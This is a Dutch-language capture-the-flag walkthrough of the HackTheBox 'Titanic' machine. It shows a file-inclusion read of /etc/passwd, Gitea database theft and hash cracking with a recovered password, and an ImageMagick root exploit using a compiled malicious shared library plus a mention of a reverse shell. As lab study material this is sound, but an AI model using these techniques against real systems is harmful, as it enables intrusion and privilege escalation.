#import "/template.typ": article

#document(
  "/writeups/titanic.html",
  title: "Titanic",
  date: datetime(year: 2025, month: 3, day: 30),
  keywords: ("linux", "easy"),
)[
  #show: article

  Op de website is er zo te zien maar 1 interactie mogelijk en dat is het boeken
  van een trip. Een call wordt hierbij gedaan waarna er een redirect is naar
  `/download?ticket=123.json`. Een snelle check met `/etc/passwd` toont dat we
  hier een file inclusion mogelijkheid hebben.

  Na het ophalen van een aantal standaard bestanden zie ik in de `/etc/hosts`
  een referentie naar `dev.titanic.htb` staan. Op dit domein lijkt een _gitea_
  applicatie te draaien.

  = Gitea

  In de git commits is te zien dat de `gitea` data folder in
  `/home/developer/gitea/data` staat. Dit combineren met de LFI die ik eerder
  gevonden heb en de volledige configuratie van gitea is uit te lezen. Hier
  staat ook in waar de database opgeslagen staat.

  Na het ophalen van de SQLite database is het mogelijk om de password hashes
  van de `developer` en `administrator` uit te lezen. Deze hashes moeten nog wel
  aangepast worden

  Met de DB kunnen we de password hashes voor de `developer` en `administrator`
  user, deze moeten nog wel rechtgetrokken worden en daar is gelukkig wat uitleg
  voor te vinden op:

  - #link(
      "https://hashcat.net/forum/thread-8391-post-44775.html#pid44775",
    )[Hashcat forum]
  - #link("https://0xdf.gitlab.io/2024/12/14/htb-compiled.html#")[0xdf writeup
      van een andere HTB box]

  Eenmaal gekraakt heb ik hiermee de credentials voor de developer gebruiker te
  pakken: `developer:25282528`. Deze credentials werken ook voor SSH.

  = Privesc

  Met `netstat -tunlp` zie ik een proces draaien op poort `37749`, een snelle
  curl toont dat dit een webserver is van "iets". Alles wat ik probeer qua
  fuzzing komt uit op een 404.

  Met verder zoeken op de server kom ik wel het volgende tegen:
  - Een docker-compose voor mysql maar er draait geen mysql
  - docker draait wel maar geen rechten
    - Mogelijke exploit via gitea? SSH is open op poort 2222 maar krijg
      public-key denied :/
  - /opt/scripts klinkt gek, waarom staat dit hier?

  == Imagemagick

  Na veel rondzoeken maar gezocht op de tools die vanuit het `scripts` bestand
  draaien. Hier staat image magick call in die uitgevoerd wordt voor alle
  plaatjes in een door ons schrijfbaar bestand. De versie van image magick hier
  is vatbaar voor een RCE exploit. Dit getest met de volgende payload:

  ```c
  #include <stdio.h>
  #include <stdlib.h>
  #include <stdio.h>
  #include <stdlib.h>
  #include <unistd.h>

  __attribute__((constructor)) void init(){
      system("whoami >> /tmp/fff/whoami.txt");
      exit(0);
  }
  ```

  ```bash
  # Compileer met
  gcc -x c -shared -fPIC -o ./libxcb.so.1 payload.c

  # Drop in
  cp libxcb.so.1 /opt/app/static/assets/images
  ```

  Hiermee zie ik uiteindelijk wel een `whoami.txt` verschijnen met daarin de
  `root` user. Dit is dus de privesc. Tijd om dit om te zetten naar een
  fatsoenlijke RCE want nu wil ik ook weten wat die poort 37749 is.

  De payload verder uitbreiden met een revshell en we hebben een root login. Op
  poort 37749 draait `containerd`.
]
